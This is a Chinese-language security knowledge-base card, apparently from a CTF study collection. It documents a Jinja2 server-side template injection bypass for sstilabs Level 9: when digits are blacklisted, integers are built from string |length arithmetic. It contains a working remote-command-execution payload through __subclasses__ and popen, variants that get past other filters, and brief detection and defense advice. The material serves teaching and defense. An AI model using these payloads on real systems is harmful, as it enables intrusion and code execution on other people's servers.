---
id: web-python-ssti-jinja2-length-arithmetic-number-construction
title: Jinja2 SSTI 数字 0-9 被黑名单：用字符串 |length 的乘加运算构造子类索引数字
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-ssti-length-arithmetic-number-construction
aliases:
- sstilabs Level 9
- length 造数
- 字符串长度算术
- 数字黑名单 SSTI
tags:
- jinja2
- ssti
- flask
- waf-bypass
- length
- number-construction
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V762
  verified_at: '2026-11-14T15:40:12+08:00'
  notes: 已对照原文与截图核对：Level9 payload（12*11+7=139）在img13回显SSTILAB{enjoy_flask_ssti}，img12回显139（截图URL截在level/7，但完整链以img13的level/9为准）；12*11+7算术正确。已修正边界描述：Jinja2内置count过滤器是length的别名（本地3.1.2实测{{'abc'|count}}=3），原卡称Jinja2中不存在有误。未验证点：未复跑靶场；子类索引139随环境变化需重枚举。
---

## 一句话结论

当 WAF 黑名单禁掉数字 `0-9` 时，Jinja2 里仍可用任意字符串字面量的 `|length` 返回值做乘加算术，构造出子类枚举所需的任意整数索引——例如 `'aaaaaaaaaaaa'|length*'aaaaaaaaaaa'|length+'aaaaaaa'|length` 即 12×11+7=139——再用 `{% set %}` 存入变量后作为 `__subclasses__()[a]` 的下标，全程不出现数字字符。

## 原理

- **`|length` 返回整数**：Jinja2 的 `length` 过滤器对字符串返回字符数；这个整数在模板表达式里可以参与 `*`、`+`、`-` 等运算，与直接写数字字面量完全等价。
- **数字只出现在「源代码文本」层面被拦**：WAF 匹配的是请求里可见的 `[0-9]` 字符；`'aaaaaaaaaaaa'|length` 在源码中只有字母，渲染时才求值为 12。Jinja2 渲染期的算术不经过 WAF。
- **构造任意整数**：把目标数字分解为较小的乘积/和即可，如 139 = 12×11+7；单字符字面量重复拼接即可得到任意长度（`'a'|length`=1，`'aaaaaaaaaaaa'`=12）。一般地，任意正整数都可由长度乘积与加法组合得到。
- **为什么先 `{% set %}`**：黑名单还可能拦截中括号或数字，把表达式赋值给变量后，`[a]` 或 `|attr('__getitem__')(a)` 的下标位置只出现变量名；也便于复用与缩短 payload。
- **同类替代**：变量名长度差（如 `zb`+`e`=29）、`dict(...)|length`（键的个数）、`range` 之外其它对象长度均可作为整数来源；本技巧与「变量名算术」「`%c` ASCII 元组」等数字构造法互斥但目标一致——绕过数字黑名单。

## 触发条件

- 目标存在 Jinja2/Flask SSTI。
- WAF 黑名单包含 `[0-9]`，但允许 `{% set %}`、字母字符串、`|length` 过滤器与运算符。
- 后续链需要整数（常见是 `__subclasses__()` 的索引），且目标环境未禁用 `length` 过滤器。

## 利用步骤

1. 确认注入：`{{7*7}}` 若因数字被拦而失败，改用 `{{'aa'|length*'aaaaaaa'|length}}` 应回显 14。
2. 确定目标子类索引：在可先行测试的环境用爆破脚本（遍历 0-299 找 `_wrap_close`/`catch_warnings`）或按已知版本确定索引（原文用 139）。
3. 用长度乘加构造该整数：`{% set a='aaaaaaaaaaaa'|length*'aaaaaaaaaaa'|length+'aaaaaaa'|length %}`（12×11+7=139）。
4. 拼完整链：`{{"".__class__.__base__.__subclasses__()[a].__init__.__globals__['popen']('type flag').read()}}`。
5. 若引号也被禁，命令与关键字改用其它编码/拼接技术（见变体）。

## PoC

sstilabs Level 9（WAF：`bl[0-9]`，目标读 flag）的可用 payload：

```jinja2
{% set a='aaaaaaaaaaaa'|length*'aaaaaaaaaaa'|length+'aaaaaaa'|length %}{{"".__class__.__base__.__subclasses__()[a].__init__.__globals__['popen']('type flag').read()}}
```

提交后回显 `SSTILAB{enjoy_flask_ssti}`；其中 `a` 渲染为 139，等价于直接写 `[139]`。

## 变体与关联

- **数字来源变体**：`'a'*12` 无法用时用重复字面量；`dict(a=1,...)|length`（键个数）；变量名长度差（`zb+e`）；`'%c'*N` 生成字符时的 N 同样可用长度算术。
- **下标形式变体**：`[a]` 被禁时用 `|attr('__getitem__')(a)`；`__getitem__` 关键字被禁时用 `dict(__get=a,item__=b)|join` 拼出。
- **关联**：[[web-python-ssti-jinja2-self-string-charset-keyword-construction]]（同时禁数字/引号/空格时与字符集索引配合使用）、[[web-python-ssti-jinja2-percent-c-char-blacklist-bypass]]（字符完全受限时用 `%c` 元组重建整条 Python 表达式）、[[web-python-ssti-jinja2-subclasses-index-rce]]（子类索引定位方法本体）。
- **边界**：`|length` 被禁用时改用其别名 `|count`（Jinja2 内置，与 `length` 同义，实测可用）或 `dict` 键个数等其它整数来源；目标 Jinja2 版本不同导致子类索引变化时，需先重新枚举。

## 检测与防御

- 检测：模板输入中出现 `|length` 与 `*`/`+` 组合、连续重复字母字面量（如 `'aaaa...'`）、`{% set %}` 后跟 `[变量]` 的链式调用；响应回显异常长字符串长度结果。
- 防御：同 SSTI 根治——禁止用户输入进模板；沙箱环境禁用 `length`、`attr` 等构造类过滤器；WAF 检测语法结构（过滤器 + 算术 + set）而非只匹配数字字符。
